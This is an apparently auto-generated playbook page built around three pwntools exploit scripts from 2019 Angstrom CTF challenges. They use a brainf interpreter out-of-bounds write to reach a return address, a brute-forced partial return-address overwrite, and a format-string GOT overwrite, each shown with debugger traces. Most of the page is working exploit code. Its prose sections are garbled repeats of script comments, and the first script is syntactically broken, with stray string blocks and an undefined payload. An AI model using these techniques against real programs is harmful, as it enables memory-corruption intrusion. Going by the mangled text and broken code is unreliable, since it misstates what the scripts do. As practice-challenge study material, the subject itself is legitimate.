# over my brain

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-FF1945D51DD530E0`
> Repository: justcatthefish/ctf-writeups
> Original path: 2019-04-25-Angstrom2019/pwn/over_my_brain/solve.py
> Source: https://github.com/justcatthefish/ctf-writeups/blob/a4f88dd9865412f41b1981fa88e5893db01e20cc/2019-04-25-Angstrom2019/pwn/over_my_brain/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `mitigations`
**Platform:** 2019 04 25 Angstrom 2019
**Difficulty:** 

## Description

!/usr/bin/env python2 -*- coding: utf-8 -*- This exploit template was generated via: $ pwn template --host shell.actf.co --port 19306 pie_shop Set up pwntools for the correct architecture context.terminal = ['tmux', 'splitw', '-h'] Many built-in settings can be controlled on the command-line and show up in "args".  For example, to dump all data sent/received, and disable ASLR for all created processes... ./exploit.py DEBUG NOASLR ./exploit.py GDB HOST=example.com PORT=4141

## Concept

!/usr/bin/env python2 -*- coding: utf-8 -*- This exploit template was generated via: $ pwn template --host shell.actf.co --port 19306 pie_shop Set up pwntools for the correct architecture context.terminal = ['tmux', 'splitw', '-h'] Many built-in settings can be controlled on the command-line and show up in "args".  For example, to dump all data sent/received, and disable ASLR for all created processes... ./exploit.py DEBUG NOASLR ./exploit.py GDB HOST=example.com PORT=4141

## Objective

Use the documented over my brain script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- over my brain
- binary_exploitation
- pie shop
- purchases

## Tools

pwntools, gdb

## Phases

### analysis: Review the documented script

!/usr/bin/env python2 -*- coding: utf-8 -*- This exploit template was generated via: $ pwn template --host shell.actf.co --port 19010 ./over_my_brain Set up pwntools for the correct architecture Many built-in settings can be controlled on the command-line and show up in "args".  For example, to dump all data sent/received, and disable ASLR for all created processes... ./exploit.py DEBUG NOASLR ./exploit.py GDB HOST=example.com PORT=4141

**Expected:** The script's inputs and assumptions match the target.

### exploitation: over my brain

Run the documented over my brain script with challenge-specific values.

```python
#!/usr/bin/env python2
# -*- coding: utf-8 -*-
# This exploit template was generated via:
# $ pwn template --host shell.actf.co --port 19010 ./over_my_brain
from pwn import *

# Set up pwntools for the correct architecture
exe = context.binary = ELF('./over_my_brain')

context.terminal = ['tmux', 'splitw', '-h']

# Many built-in settings can be controlled on the command-line and show up
# in "args".  For example, to dump all data sent/received, and disable ASLR
# for all created processes...
# ./exploit.py DEBUG NOASLR
# ./exploit.py GDB HOST=example.com PORT=4141
host = args.HOST or 'shell.actf.co'
port = int(args.PORT or 19010)

def local(argv=[], *a, **kw):
    '''Execute the target binary locally'''
    if args.GDB:
        return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
    else:
        return process([exe.path] + argv, *a, **kw)

def remote(argv=[], *a, **kw):
    '''Connect to the process on the remote host'''
    io = connect(host, port)
    if args.GDB:
        gdb.attach(io, gdbscript=gdbscript)
    return io

def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.LOCAL:
        return local(argv, *a, **kw)
    else:
        return remote(argv, *a, **kw)

# Specify your GDB script here for debugging
# GDB will be launched if the exploit is run via e.g.
# ./exploit.py GDB
#gdbscript = '''
#break *<REDACTED_FLAG>
#continue
#'''.format(**locals())

gdbscript = '''
b *0x401428
ignore 1 8
continue'''

#===========================================================
#                    EXPLOIT GOES HERE
#===========================================================
# Arch:     amd64-64-little
# RELRO:    Partial RELRO
# Stack:    No canary found
# NX:       NX enabled
# PIE:      No PIE (0x400000)

io = start()

# We need to change `i` so cells+i points to retaddr
#
# [ ] >+].`
# Stops at i=288 which is nice:
# (b *0x401428  b *0x401428
Breakpoint 6 at 0x401428
"""
# As we can see, with this input, the cells+i is not that far from retaddr, we can manually set it!
"""
pwndbg> r
Starting program: /home/dc/angstromctf/over_my_brain_pwn/over_my_brain
enter some brainf code: +[>>+].
cells=0x7fffffffdc40, i (0x7fffffffdd64)=288, p (0x7fffffffdd60)=6

Breakpoint 6, 0x0000000000401428 in main ()
pwndbg> retaddr
0x7fffffffdd88 —▸ 0x7ffff7a05b97 (__libc_start_main+231) ◂— mov    edi, eax
0x7fffffffde48 —▸ 0x40110e (_start+46) ◂— hlt
pwndbg> distance 0x7fffffffdc40+288 0x7fffffffdd88
0x7fffffffdd60->0x7fffffffdd88 is 0x28 bytes (0x5 words)
"""

# For example this is too far:
"""
pwndbg> r
Starting program: /home/dc/angstromctf/over_my_brain_pwn/over_my_brain
enter some brainf code: +[>>>>>>>>>>>>>>>>>>>>>>>>>>+].
cells=0x7fffffffdc40, i (0x7fffffffdd64)=468, p (0x7fffffffdd60)=30

Breakpoint 6, 0x0000000000401428 in main ()

pwndbg> retaddr
0x7fffffffdd88 —▸ 0x7ffff7a05b97 (__libc_start_main+231) ◂— mov    edi, eax
0x7fffffffde48 —▸ 0x40110e (_start+46) ◂— hlt

pwndbg> distance 0x7fffffffdc40+468 0x7fffffffdd88
0x7fffffffde14->0x7fffffffdd88 is -0x8c bytes (-0x12 words)

pwndbg> distance 0x7fffffffdc40+468 0x7fffffffde48
0x7fffffffde14->0x7fffffffde48 is 0x34 bytes (0x6 words)
"""

# But we can take 1st attempt and manually add `i`:
# But.. this will let us change the __libc_start_main+231
# This is not a nice address
"""
pwndbg> r
Starting program: /home/dc/angstromctf/over_my_brain_pwn/over_my_brain
enter some brainf code: +[>>+].>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>.
cells=0x7fffffffdc40, i (0x7fffffffdd64)=288, p (0x7fffffffdd60)=6

Breakpoint 6, 0x0000000000401428 in main ()
pwndbg> c
Continuing.
cells=0x7fffffffdc40, i (0x7fffffffdd64)=328, p (0x7fffffffdd60)=47

Breakpoint 6, 0x0000000000401428 in main ()
pwndbg> retaddr
0x7fffffffdd88 —▸ 0x7ffff7a05b97 (__libc_start_main+231) ◂— mov    edi, eax
0x7fffffffde48 —▸ 0x40110e (_start+46) ◂— hlt
pwndbg> distance 0x7fffffffdc40+328 0x7fffffffdd88
0x7fffffffdd88->0x7fffffffdd88 is 0x0 bytes (0x0 words)
"""
# So we can take 2nd attempt = when we get +468, increment `i` manually to the 2nd retaddr and change it to flag!

# This looks good:
"""
pwndbg> r
Starting program: /home/dc/angstromctf/over_my_brain_pwn/over_my_brain
enter some brainf code: +[>>>>>>>>>>>>>>>>>>>>>>>>>>+].>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>.
cells=0x7fffffffdc40, i (0x7fffffffdd64)=468, p (0x7fffffffdd60)=30

Breakpoint 6, 0x0000000000401428 in main ()
pwndbg> c
Continuing.
cells=0x7fffffffdc40, i (0x7fffffffdd64)=520, p (0x7fffffffdd60)=83

Breakpoint 6, 0x0000000000401428 in main ()
pwndbg> retaddr
0x7fffffffdd88 —▸ 0x7ffff7a05b97 (__libc_start_main+231) ◂— mov    edi, eax
0x7fffffffde48 —▸ 0x40110e (_start+46) ◂— hlt
pwndbg> distance 0x7fffffffdc40+520 0x7fffffffde48
0x7fffffffde48->0x7fffffffde48 is 0x0 bytes (0x0 words)
"""

# This input sets us at i=520 == retaddr to _start+46
# +[>>>>>>>>>>>>>>>>>>>>>>>>>>+].>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>.

# This sets retaddr to _start+30
# +[>>>>>>>>>>>>>>>>>>>>>>>>>>+].>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>.[-].

# +[>+].
# i=288

#pwndbg> distance 0x7fffffffdc40+288 0x7fffffffdd88
#0x7fffffffdd60->0x7fffffffdd88 is 0x28 bytes (0x5 words)

# +[>+]>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>.

## print retaddr+1 and LOOP:
# +[>+]>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>.-------

io.recvuntil('code: ')
io.sendline('+[>+]>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>.-------')
a = io.recv(1)
io.recvuntil('code: ')
io.sendline('+[>+]>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>.+]>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>.+]>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>.+]>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>.+]>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>.+]>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>.+]>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>.+]>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>',
    # 17
    '+'*0xd,
    '>.'
    '+'*9,
    '>',
    '+'*17,
    '.'
    # 9
    # d
]

payload = ''.join(payload)
#assert len(payload)<=144, 'too long %d' % len(payload)
#io.sendline(payload)

io.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### analysis: Review the documented script

!/usr/bin/env python2 -*- coding: utf-8 -*- This exploit template was generated via: $ pwn template --host shell.actf.co --port 19306 pie_shop Set up pwntools for the correct architecture context.terminal = ['tmux', 'splitw', '-h'] Many built-in settings can be controlled on the command-line and show up in "args".  For example, to dump all data sent/received, and disable ASLR for all created processes... ./exploit.py DEBUG NOASLR ./exploit.py GDB HOST=example.com PORT=4141

**Expected:** The script's inputs and assumptions match the target.

### exploitation: pie shop

Run the documented pie shop script with challenge-specific values.

```python
#!/usr/bin/env python2
# -*- coding: utf-8 -*-
# This exploit template was generated via:
# $ pwn template --host shell.actf.co --port 19306 pie_shop
from pwn import *

# Set up pwntools for the correct architecture
exe = context.binary = ELF('pie_shop')

#context.terminal = ['tmux', 'splitw', '-h']
# Many built-in settings can be controlled on the command-line and show up
# in "args".  For example, to dump all data sent/received, and disable ASLR
# for all created processes...
# ./exploit.py DEBUG NOASLR
# ./exploit.py GDB HOST=example.com PORT=4141
host = args.HOST or 'shell.actf.co'
port = int(args.PORT or 19306)

def local(argv=[], *a, **kw):
    '''Execute the target binary locally'''
    if args.GDB:
        return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
    else:
        return process([exe.path] + argv, *a, **kw)

def remote(argv=[], *a, **kw):
    '''Connect to the process on the remote host'''
    io = connect(host, port)
    if args.GDB:
        gdb.attach(io, gdbscript=gdbscript)
    return io

def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.LOCAL:
        return local(argv, *a, **kw)
    else:
        return remote(argv, *a, **kw)

# Specify your GDB script here for debugging
# GDB will be launched if the exploit is run via e.g.
# ./exploit.py GDB
gdbscript = ''
#break *<REDACTED_FLAG>
#continue
#'''.format(**locals())

#===========================================================
#                    EXPLOIT GOES HERE
#===========================================================
# Arch:     amd64-64-little
# RELRO:    Partial RELRO
# Stack:    No canary found
# NX:       NX enabled
# PIE:      PIE enabled
flag_ea = exe.functions['flag'].address + 4
payload = 'a'*0x48 + p16(flag_ea) + '\n'

write('payload', payload)

while 1:
    with start() as io:
        io.recvuntil('rhubarb pies...\n')
        io.recvuntil('do you want? ')
        io.send(payload)
        io.recvuntil('that one.\n')
        x = io.recv()
        print(x)
        if 'actf' in x.lower():
            print("FLAG %s" % x)
            break
```

**Expected:** The script produces the documented output or exploit result.

### analysis: Review the documented script

!/usr/bin/env python2 -*- coding: utf-8 -*- This exploit template was generated via: $ pwn template --host shell.actf.co --port 19011 purchases Set up pwntools for the correct architecture Many built-in settings can be controlled on the command-line and show up in "args".  For example, to dump all data sent/received, and disable ASLR for all created processes... ./exploit.py DEBUG NOASLR ./exploit.py GDB HOST=example.com PORT=4141

**Expected:** The script's inputs and assumptions match the target.

### exploitation: purchases

Run the documented purchases script with challenge-specific values.

```python
#!/usr/bin/env python2
# -*- coding: utf-8 -*-
# This exploit template was generated via:
# $ pwn template --host shell.actf.co --port 19011 purchases
from pwn import *

# Set up pwntools for the correct architecture
exe = context.binary = ELF('purchases')

# Many built-in settings can be controlled on the command-line and show up
# in "args".  For example, to dump all data sent/received, and disable ASLR
# for all created processes...
# ./exploit.py DEBUG NOASLR
# ./exploit.py GDB HOST=example.com PORT=4141
host = args.HOST or 'shell.actf.co'
port = int(args.PORT or 19011)

def local(argv=[], *a, **kw):
    '''Execute the target binary locally'''
    if args.GDB:
        return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
    else:
        return process([exe.path] + argv, *a, **kw)

def remote(argv=[], *a, **kw):
    '''Connect to the process on the remote host'''
    io = connect(host, port)
    if args.GDB:
        gdb.attach(io, gdbscript=gdbscript)
    return io

def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.LOCAL:
        return local(argv, *a, **kw)
    else:
        return remote(argv, *a, **kw)

# Specify your GDB script here for debugging
# GDB will be launched if the exploit is run via e.g.
# ./exploit.py GDB
gdbscript = '''
break *<REDACTED_FLAG>
continue
'''.format(**locals())

#===========================================================
#                    EXPLOIT GOES HERE
#===========================================================
# Arch:     amd64-64-little
# RELRO:    Partial RELRO
# Stack:    Canary found
# NX:       NX enabled
# PIE:      No PIE (0x400000)

io = start()

"""
$6 │ rsp  0x7fffffffdd10 ◂— 0xb /* '\x0b' */
$7 │      0x7fffffffdd18 ◂— 0x3e8f7dd7660
$8 │ rdi  0x7fffffffdd20 ◂— '1:%1$p|2:%2$p|3:%3$p|4:%4$p|5:%5$p|6:%6$p|7:%7$p|8:%8$p'
$9 │      0x7fffffffdd28 ◂— ':%2$p|3:%3$p|4:%4$p|5:%5$p|6:%6$p|7:%7$p|8:%8$p'
 │      0x7fffffffdd30 ◂— '%3$p|4:%4$p|5:%5$p|6:%6$p|7:%7$p|8:%8$p'
 │      0x7fffffffdd38 ◂— '4$p|5:%5$p|6:%6$p|7:%7$p|8:%8$p'
 │      0x7fffffffdd40 ◂— '$p|6:%6$p|7:%7$p|8:%8$p'
 │       0x7fffffffdd48 ◂— 'p|7:%7$p|8:%8$p'
 |      0x7fffffffdd50 ◂— 0x702438253a387c /* '|8:%8$p' */
15 │      0x7fffffffdd58 —▸ 0x401000 (_init) ◂— endbr64
16 │      0x7fffffffdd60 —▸ 0x7fffffffde50 ◂— 0x1    retaddr
# We need to overwrite got
got_puts = 0x404018
# [0x404018] puts@GLIBC_2.2.5 -> 0x401036 (puts@plt+6) ◂— push   0 /* 'h' */

# Flag addr     = 0x40 11 b6
# Puts default  = 0x40 10 36
# We need to overwrite just 2 bytes

# $8 == buffer
# $9 == buffer+8
# $10 == buffer+16
# $11 == buffer+24
# $12 == buffer+32
# $13 == buffer+32

# write 0x11=17
# write 0xb6=182 = 165 + 17
payload = "%017u%12$hhn%0165u%13$hhn"
# We must now fill the rest of buffer and put got_puts+7, got_puts+6 addresses!
payload += 'a'
payload += '\x00' * (32-len(payload))
payload += p64(got_puts+1)
payload += p64(got_puts)
payload += '\n'

io.recvuntil('What item would you like to purchase? ')
io.send(payload)

io.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `justcatthefish/ctf-writeups`
- Path: `2019-04-25-Angstrom2019/pwn/over_my_brain/solve.py`
- Commit: `a4f88dd9865412f41b1981fa88e5893db01e20cc`
- URL: https://github.com/justcatthefish/ctf-writeups/blob/a4f88dd9865412f41b1981fa88e5893db01e20cc/2019-04-25-Angstrom2019/pwn/over_my_brain/solve.py
- Source: https://github.com/justcatthefish/ctf-writeups/blob/a4f88dd9865412f41b1981fa88e5893db01e20cc/2019-04-25-Angstrom2019/pwn/pie_shop/solve.py
- Source: https://github.com/justcatthefish/ctf-writeups/blob/a4f88dd9865412f41b1981fa88e5893db01e20cc/2019-04-25-Angstrom2019/pwn/purchases/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
